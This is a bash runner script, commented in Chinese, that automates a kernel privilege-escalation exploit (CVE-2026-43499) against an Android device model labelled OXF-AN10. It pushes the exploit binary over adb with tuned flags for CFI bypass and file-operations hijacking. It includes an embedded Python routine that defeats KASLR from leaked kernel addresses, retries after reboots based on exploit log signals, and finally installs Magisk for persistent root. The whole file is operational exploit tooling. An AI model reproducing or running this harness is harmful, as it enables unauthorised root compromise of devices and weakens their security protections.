#!/usr/bin/env bash
# OXF-AN10 4.2.0.120 专用提权 runner (derived from run_oxf.sh; label _420 binary + symbols_42_118fmt + EXP_FOPS_ROUTE=1)
# 用法:
#   bash run_oxf.sh                        # 默认 3 轮
#   bash run_oxf.sh 5                      # 5 轮
#   bash run_oxf.sh 3 --perf               # 用 perf_leak 算 base 后再跑（绕过 tracefs 权限）
#   bash run_oxf.sh 0 --no-magisk          # 只提权不装 Magisk
#   bash run_oxf.sh 3 --perf --no-reboot   # 轮间不 reboot（本 boot 已 root 时补装后几层）
#
# 两条 KASLR 路径：
#   A) 默认 —— exploit 自己从 /sys/kernel/tracing 泄露（需要 tracefs 可写）
#   B) --perf —— 先用 perf_leak 采样算出 base，再以 SLIDE_BASE=<base> 注入
#      （不需要任何内核写权限，历史 128 轮验证过的路径）
#
# 路径全部可用环境变量覆盖（见 repro/README.md）：
#   REPRO_ADB    adb 路径（默认 PATH 里的 adb）
#   REPRO_BIN    编译产物目录（默认 <repo>/repro/bin）
#   PERF_LEAK    KASLR 采样工具（--perf 必需）
#   SYMBOLS      symbols_*.txt（--perf 必需）
#   REPRO_LOGS   日志目录（默认 <repo>/logs）
#   PYBIN        python 解释器（默认自动找 python3/python）
set -u
export MSYS2_ARG_CONV_EXCL='*'
HERE="$(cd "$(dirname "$0")" && pwd)"
ROOT="$(cd "$HERE/.." && pwd)"
ADB="${REPRO_ADB:-adb}"
BIN="${REPRO_BIN:-$HERE/bin42}"
LOGDIR="${REPRO_LOGS:-$HERE/logs}"
[ -d "$LOGDIR" ] || LOGDIR="$ROOT/logs"
mkdir -p "$LOGDIR"

# 可选依赖：auto-detect，找不到就在 --perf 时明确报错，而不是 unbound variable
pick() { local c; for c in "$@"; do [ -f "$c" ] && { printf '%s' "$c"; return 0; }; done; return 1; }
PERF_LEAK="${PERF_LEAK:-$(pick "$BIN/perf_leak" "$ROOT/perf_leak" "$HERE/perf_leak" || true)}"
SYMBOLS="${SYMBOLS:-$(pick "$ROOT/ota420/symbols_42_118fmt.txt" || true)}"
PYBIN="${PYBIN:-}"
if [ -z "$PYBIN" ]; then
  # 必须实跑一次：Windows 上 python3 常是 Microsoft Store 的占位 stub（能 command -v 到但不出输出）
  for c in python3 python; do
    command -v "$c" >/dev/null 2>&1 || continue
    [ "$("$c" -c 'print(1)' 2>/dev/null)" = "1" ] && { PYBIN="$c"; break; }
  done
fi

RDIR=/data/local/tmp/magisk-adb
ROUNDS=${1:-3}
shift 2>/dev/null || true
DO_MAGISK=1
USE_PERF=0
DO_REBOOT=1
for a in "$@"; do
  [ "$a" = "--no-magisk" ] && DO_MAGISK=0
  [ "$a" = "--perf" ]      && USE_PERF=1
  [ "$a" = "--no-reboot" ] && DO_REBOOT=0
done
LOG="$LOGDIR/run_$(date +%Y%m%d_%H%M%S).log"

# 已验证生效的参数组合（改任何一项都要重新验证 punch 成功率）
# 注意：KEEPER / CFI / NO_KEEPER 都是 getenv() 存在即生效，不能写 =0，只能整段不传。
KEEPER_ENV=""
[ "${NO_KEEPER:-0}" = "1" ] && KEEPER_ENV="NO_KEEPER=1"
CFI_ENV=""
[ "${CFI_SKIP_BOOTID:-0}" = "1" ] && CFI_ENV="CFI_SKIP_BOOTID=1"
ENVSTR="LD_PRELOAD=/data/local/tmp/cve.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 \
SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=${EXPLOIT_ATTEMPTS:-1} SVC_PERM=${SVC_PERM:-1} SVC_HVC3=1 SKIP_CGROUP=1 SKIP_HU=1 \
${KEEPER_ENV:-} CFI_SKIP_BOOTID=1 EXP_FOPS_ROUTE=1 /system/bin/true"
ENVSTR=$(printf '%s' "$ENVSTR" | tr -s ' \n' ' ')

say() { echo "$*" | tee -a "$LOG"; }
run() { echo "\$ $*" >>"$LOG"; "$@" >>"$LOG" 2>&1; }
# adb 是 Windows 程序（MSYS/WSL 下），本地路径必须转成 Windows 路径
wp() { if command -v wslpath >/dev/null 2>&1; then wslpath -w "$1"; elif command -v cygpath >/dev/null 2>&1; then cygpath -w "$1"; else printf '%s' "$1"; fi; }

# ---------- 开工前自检 ----------
preflight() {
  local bad=0
  command -v "$ADB" >/dev/null 2>&1 || [ -x "$ADB" ] || { say "  [x] adb 不可用: $ADB（设 REPRO_ADB=/path/to/adb）"; bad=1; }
  for f in cve-2026-43499 hu; do
    [ -f "$BIN/$f" ] && say "  [ok] $BIN/$f" || { say "  [x] 缺 $BIN/$f → 先在 lion-port/ 跑 build_oxf.sh"; bad=1; }
  done
  [ -f "$BIN/magisk-43499-device.sh" ] && say "  [ok] $BIN/magisk-43499-device.sh" \
    || { say "  [x] 缺 $BIN/magisk-43499-device.sh（Magisk 部署脚本）"; bad=1; }
  [ -d "$BIN/magisk-payload" ] && say "  [ok] $BIN/magisk-payload" \
    || { say "  [x] 缺 $BIN/magisk-payload（从 Magisk-31.1.apk 里取 lib/arm64-v8a 与 assets）"; bad=1; }
  if [ "$USE_PERF" = "1" ]; then
    [ -n "$PERF_LEAK" ] && [ -f "$PERF_LEAK" ] && say "  [ok] perf_leak: $PERF_LEAK" \
      || { say "  [x] --perf 需要 perf_leak（设 PERF_LEAK=...）"; bad=1; }
    [ -n "$SYMBOLS" ] && [ -f "$SYMBOLS" ] && say "  [ok] symbols: $SYMBOLS" \
      || { say "  [x] --perf 需要 symbols_*.txt（设 SYMBOLS=...）"; bad=1; }
    [ -n "$PYBIN" ] && say "  [ok] python: $PYBIN" || { say "  [x] --perf 需要 python3"; bad=1; }
  fi
  [ "$bad" = "0" ]
}

# ---------- helpers ----------
dev_ok() {
  local d r
  d=$(timeout 8 "$ADB" devices 2>/dev/null | sed -n '2p' | tr -d '\r')
  case "$d" in *device) r=$(timeout 8 "$ADB" shell "echo ok" 2>&1 | tr -d '\r\n'); [ "$r" = "ok" ] && return 0;; esac
  return 1
}
wait_device() {
  local t=${1:-300} i
  for ((i=0; i<t/5; i++)); do dev_ok && return 0; sleep 5; done
  return 1
}
wait_boot() {
  local i bc up
  for i in $(seq 1 60); do
    bc=$(timeout 10 "$ADB" shell "getprop sys.boot_completed" 2>&1 | tr -d '\r\n')
    up=$(timeout 10 "$ADB" shell "cut -d' ' -f1 /proc/uptime" 2>&1 | tr -d '\r\n' | cut -d. -f1)
    [ "$bc" = "1" ] && [ "${up:-0}" -gt 120 ] 2>/dev/null && { say "  已开机 (uptime=${up}s)"; return 0; }
    sleep 6
  done
  return 1
}

# ---------- perf_leak base sampling ----------
PERF_BASE=""
sample_base_perf() {
  local tag="sb$$" out rounds
  say "  [perf] 采样 KASLR base (perf_leak 10 800 x${PERF_ROUNDS:-5})..."
  timeout 60 "$ADB" push "$(wp "$PERF_LEAK")" /data/local/tmp/perf_leak >/dev/null 2>&1
  timeout 20 "$ADB" shell "chmod 755 /data/local/tmp/perf_leak" >/dev/null 2>&1
  rounds=$(seq 1 "${PERF_ROUNDS:-5}" | tr '\n' ' ')
  timeout 220 "$ADB" shell "cd /data/local/tmp && for i in $rounds; do ./perf_leak 10 800 > $tag\$i.txt 2>/dev/null; done; cat $tag*.txt > ips_$tag.txt; rm -f $tag*.txt" >/dev/null 2>&1
  # 只去掉 CR，保留行结构（早期版本用 tr -d '\r\n' 会把整份采样压成一行 → 反算必然 NONE）
  timeout 30 "$ADB" shell "cat /data/local/tmp/ips_$tag.txt 2>/dev/null" 2>&1 | tr -d '\r' > "$LOGDIR/ips_$tag.txt"
  # 注意：heredoc 用 'PY' 引号形式 → 不做 shell 展开，参数一律走环境变量传入；
  # 且必须显式 wp() 转 Windows 路径（MSYS 不会替我们转换 SYM 这类自定义变量）
  out=$(SYM="$(wp "$SYMBOLS")" LOGD="$(wp "$LOGDIR")" TAG="$tag" "$PYBIN" - <<'PYEOF2'
import sys, bisect, collections, os
tag = os.environ["TAG"]; ROOT = os.environ["LOGD"]; SYM = os.environ["SYM"]
TB = 0xffffffc010000000
offs = []
with open(SYM, encoding="utf-8", errors="ignore") as fh:
    for line in fh:
        p = line.split()
        if len(p) < 4 or p[2] != "FUNC":
            continue
        try:
            offs.append(int(p[0], 16) - TB)
        except ValueError:
            continue
offs.sort()
path = os.path.join(ROOT, "ips_" + tag + ".txt")
ips = sorted({int(l.strip(), 16) for l in open(path) if len(l.strip()) == 16})
n = len(ips)
if n < 50:
    print("NONE 0 0 0"); raise SystemExit(0)
votes = collections.Counter()
for ip in ips[:10]:
    for off in offs:
        b = ip - off
        if b & 0x7ffff:
            continue
        if b < 0xffffff8000000000 or b > 0xffffffffffffffff:
            continue
        votes[b] += 1
best = []
for b, c in votes.most_common(14):
    near = tot = 0
    for ip in ips:
        o = ip - b
        i = bisect.bisect_right(offs, o) - 1
        if i < 0:
            tot = 10 ** 9; break
        d = o - offs[i]; tot += d
        if d < 0x300:
            near += 1
    best.append((tot, -near, b, c))
best.sort()
if not best:
    print("NONE 0 %d 0" % n); raise SystemExit(0)
print(f"{best[0][2]:#x} {-best[0][1]} {n} {100 * (-best[0][1]) // max(n, 1)}")
PYEOF2
)
  PERF_BASE=$(echo "$out" | awk '{print $1}')
  local near n q
  near=$(echo "$out" | awk '{print $2}'); n=$(echo "$out" | awk '{print $3}'); q=$(echo "$out" | awk '{print $4}')
  say "  [perf] base=$PERF_BASE near=$near/$n (${q}%)"
  [ "$PERF_BASE" = "NONE" ] && { PERF_BASE=""; return 1; }
  return 0
}

# ---------- stage 1: exploit ----------
try_root() {
  local round=$1
  local outc="$LOGDIR/exp_round${round}.txt"
  say ""
  say "---------- [阶段1] 提权  第 $round/$ROUNDS 轮 ----------"
  wait_boot || { say "  [!] 开机等待超时"; return 1; }

  run "$ADB" shell "rm -f /data/local/tmp/.cve_miscfops_poison /data/local/tmp/exp.log"
  run "$ADB" push "$(wp "$BIN/cve-2026-43499")" /data/local/tmp/cve.so
  run "$ADB" shell "chmod 755 /data/local/tmp/cve.so"

  local envx="$ENVSTR"
  if [ "$USE_PERF" = "1" ]; then
    sample_base_perf || { say "  [!] perf_leak 采样失败"; return 1; }
    envx="SLIDE_BASE=$PERF_BASE $ENVSTR"
    say "  执行 exploit (SLIDE_BASE=$PERF_BASE, EXPLOIT_ATTEMPTS=${EXPLOIT_ATTEMPTS:-1})..."
  else
    say "  执行 exploit (tracefs 自泄露, EXPLOIT_ATTEMPTS=${EXPLOIT_ATTEMPTS:-1})..."
  fi
  timeout 600 "$ADB" shell "$envx" >"$outc" 2>&1
  sed 's/\x1b\[[0-9;]*m//g' "$outc" >>"$LOG"

  local sl rl rt ec
  sl=$(grep -ac "slide=" "$outc" 2>/dev/null); sl=${sl:-0}
  rl=$(grep -ac "redirect live" "$outc" 2>/dev/null); rl=${rl:-0}
  rt=$(grep -ac "root=1" "$outc" 2>/dev/null); rt=${rt:-0}
  ec=$(grep -ac "exploit completed" "$outc" 2>/dev/null); ec=${ec:-0}
  say "  [判定] slide=$sl  redirect_live=$rl  root=1:$rt  completed=$ec"

  sed 's/\x1b\[[0-9;]*m//g' "$outc" | grep -aE "slide=|redirect live|root=|exploit completed|cfi |leak failed|stage failed|panic" | head -20 | while read -r l; do say "    $l"; done

  if [ "${rl:-0}" -gt 0 ] 2>/dev/null && [ "${rt:-0}" -gt 0 ] 2>/dev/null && [ "${ec:-0}" -gt 0 ] 2>/dev/null; then
    say "  [OK] 提权成功"
    return 0
  fi
  say "  [x] 本轮失败"

  # ★ 参考 IonStack-HW OPTIMIZATION.md §7：
  #   CFI pread==0 是真实的 ashmem read EOF，说明 misc.fops 从未被劫持、
  #   内核没被改过 -> 不毒化、可在同一 boot 内重试；
  #   只有 hijacked-but-wrong（read!=0 但不对，或已被改）才必须 reboot。
  # 注意：exploit 收尾会打印 "left patched"，但那是它去 restore 一个"从未被改过"
  # 的指针、被内核以 ENOTTY 拒绝后的措辞，不代表真的落下过假 fops。
  # 权威信号是 pread==0（真实 ashmem EOF）→ not_hijacked，可安全同 boot 重试。
  #
  # ★ 2026-12-04 21:2x 实测修正（5 次全败的经验）：
  #   pread==0 并不等于"内核干净"。判据必须叠加 CFI 阶段入口的 ashmem 探测：
  #     cfi: probe SET_NAME=0/0   → 假 fops 已正确落位（真实成功路径）
  #     cfi: probe SET_NAME=-1/25 → ENOTTY，说明 ashmem_misc.fops 已被写成
  #                                 无效指针（假 fops 落在了不属于本进程的页，
  #                                 即 object_index 选错/回收未命中）。
  #   此时本 boot 内 /dev/ashmem 已废，再重试必然同样 -1/25，只能 reboot。
  probe_ok=0
  grep -aq 'cfi: probe SET_NAME=0/0' "$outc" && probe_ok=1
  if [ "$probe_ok" = "0" ] && grep -aq 'cfi: probe SET_NAME=-1/25' "$outc"; then
    say "  [~] ashmem 已被写成无效 fops（probe ENOTTY）→ 本 boot 内不可重试，需重启"
    return 1
  fi
  if grep -aq 'read=0000000000000000' "$outc"; then
    say "  [~] misc.fops 未被劫持（pread==0）且 ashmem 正常 → 同 boot 内重试"
    return 2
  fi
  return 1
}

# ---------- stage 2: magisk ----------
install_magisk() {
  say ""
  say "---------- [阶段2] 安装 Magisk ----------"

  say "  部署 hu..."
  run "$ADB" push "$(wp "$BIN/hu")" /data/local/tmp/hu
  run "$ADB" shell "chmod 755 /data/local/tmp/hu"

  say "  部署 Magisk payload..."
  run "$ADB" shell "mkdir -p $RDIR/assets"
  for f in magisk magisk32 magiskboot magiskinit magiskpolicy busybox; do
    run "$ADB" push "$(wp "$BIN/magisk-payload/arm64-v8a/$f")" "$RDIR/$f"
  done
  for f in addon.d.sh app_functions.sh boot_patch.sh module_installer.sh uninstaller.sh util_functions.sh; do
    run "$ADB" push "$(wp "$BIN/magisk-payload/assets/$f")" "$RDIR/assets/$f"
  done
  run "$ADB" push "$(wp "$BIN/magisk-43499-device.sh")" "$RDIR/setup.sh"
  run "$ADB" shell "chmod -R 755 $RDIR"

  say "  执行 Magisk live 安装（停/起 zygote，屏幕会闪）..."
  local upout="$LOGDIR/magisk_up.txt"
  timeout 300 "$ADB" shell "/data/local/tmp/hu sh $RDIR/setup.sh up" >"$upout" 2>&1
  sed 's/\x1b\[[0-9;]*m//g' "$upout" | tee -a "$LOG" | tail -20
  if grep -aq "magiskd" "$upout"; then say "  [OK] magiskd 已启动"; else say "  [!] 未见 magiskd"; fi

  say "  安装 Magisk 管理器 APK..."
  if "$ADB" shell "pm list packages" 2>/dev/null | tr -d '\r' | grep -q "com.topjohnwu.magisk"; then
    say "  已安装，跳过"
  else
    # adb install 的 streamed 路径在本设备会触发 system_server 崩溃,
    # 唯一稳定路径是 install-create / write / commit 三段式。
    say "  push APK -> /data/local/tmp/m.apk"
    run "$ADB" push "$(wp "$BIN/Magisk-31.1.apk")" /data/local/tmp/m.apk
    sess=$("$ADB" shell "pm install-create -r -g 2>&1" 2>/dev/null | tr -d '\r' | grep -oE '\[[0-9]+\]' | tr -d '[]')
    say "  install session=$sess"
    if [ -n "$sess" ]; then
      run "$ADB" shell "pm install-write $sess base /data/local/tmp/m.apk"
      run "$ADB" shell "pm install-commit $sess"
    fi
    muid=$("$ADB" shell "cmd package list packages -U com.topjohnwu.magisk 2>/dev/null" 2>/dev/null | tr -d '\r' | grep -oE 'uid:[0-9]+' | cut -d: -f2)
    say "  Manager uid=${muid:-<unknown>}"
    [ -n "${muid:-}" ] && run "$ADB" shell "su -c '/debug_ramdisk/magisk --sqlite \"REPLACE INTO policies (uid,policy,until,logging,notification) VALUES($muid,2,0,1,1)\"'"
  fi

  say ""
  say "---------- [验证] ----------"
  for c in "su -c id" "/debug_ramdisk/magisk -v"; do
    say "  \$ adb shell $c"
    timeout 30 "$ADB" shell "$c" 2>&1 | tr -d '\r' | tee -a "$LOG" | sed 's/^/    /'
  done
}

# ---------- main ----------
say "============================================================"
say "   OXF-AN10 一键 root + Magisk  (CVE-2026-43499)"
say "============================================================"
say "  轮数: $ROUNDS   日志: $LOG"
say "  adb : $ADB"
say "  bin : $BIN"
[ "$USE_PERF" = "1" ] && say "  perf: $PERF_LEAK   symbols: $SYMBOLS   python: $PYBIN"

say ""
say "---------- [0] 开工自检 ----------"
preflight || { say "!! 自检未通过，未接触设备"; exit 2; }

wait_device 120 || { say "!! 设备未连接，退出"; exit 2; }
say "  设备: $(timeout 10 "$ADB" shell "getprop ro.product.model; getprop ro.build.version.incremental" 2>&1 | tr -d '\r' | tr '\n' ' ')"

OK=0
SAME=0
r=0
while [ "$r" -lt "$ROUNDS" ]; do
  r=$((r + 1))
  try_root "$r"; rc=$?
  if [ "$rc" = "0" ]; then OK=1; break; fi
  if [ "$rc" = "2" ] && [ "$SAME" -lt 3 ]; then
    SAME=$((SAME + 1))
    say "  ↻ 同 boot 安全重试 $SAME/3（不 reboot，内核未改动）"
    r=$((r - 1))
    sleep 10
    continue
  fi
  if [ "$r" -lt "$ROUNDS" ] && [ "$DO_REBOOT" = "1" ]; then
    say "  重启设备重试..."
    timeout 20 "$ADB" kill-server  >/dev/null 2>&1
    timeout 20 "$ADB" start-server >/dev/null 2>&1
    sleep 3
    timeout 20 "$ADB" reboot >/dev/null 2>&1
    sleep 30
    wait_device 300 || { say "!! 设备未回来"; break; }
  fi
done

if [ "$OK" = "0" ]; then
  say ""
  say "============================================================"
  say "  [FAIL] $ROUNDS 轮提权都失败"
  say "  建议: 设备冷却 10-15 分钟后重试"
  say "  日志: $LOG"
  say "============================================================"
  exit 1
fi

if [ "$DO_MAGISK" = "1" ]; then install_magisk; fi
say ""
say "完成。日志: $LOG"